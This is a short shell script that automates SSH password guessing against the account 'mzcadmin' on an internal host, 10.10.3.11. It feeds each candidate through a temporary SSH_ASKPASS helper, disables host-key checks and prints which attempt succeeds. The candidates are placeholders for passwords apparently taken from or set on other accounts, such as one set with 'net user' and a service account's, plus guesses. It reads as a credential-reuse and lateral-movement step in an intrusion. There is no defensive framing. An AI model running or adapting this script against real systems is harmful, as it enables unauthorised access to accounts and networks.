printf '#!/bin/sh\necho "$PW"\n' > /tmp/ap.sh
chmod +x /tmp/ap.sh
for PW in '<adm.r.cruz password set with net user>' '<helpdesk.temp password>' '<guessed password 1>' '<svc_settle password>' '<guessed password 2>' '<guessed password 3>' '<guessed password 4>'; do
  export PW
  R=$(SSH_ASKPASS=/tmp/ap.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=4 -o NumberOfPasswordPrompts=1 mzcadmin@10.10.3.11 id 2>&1 | tail -1)
  echo "PW=$PW => $R"
done
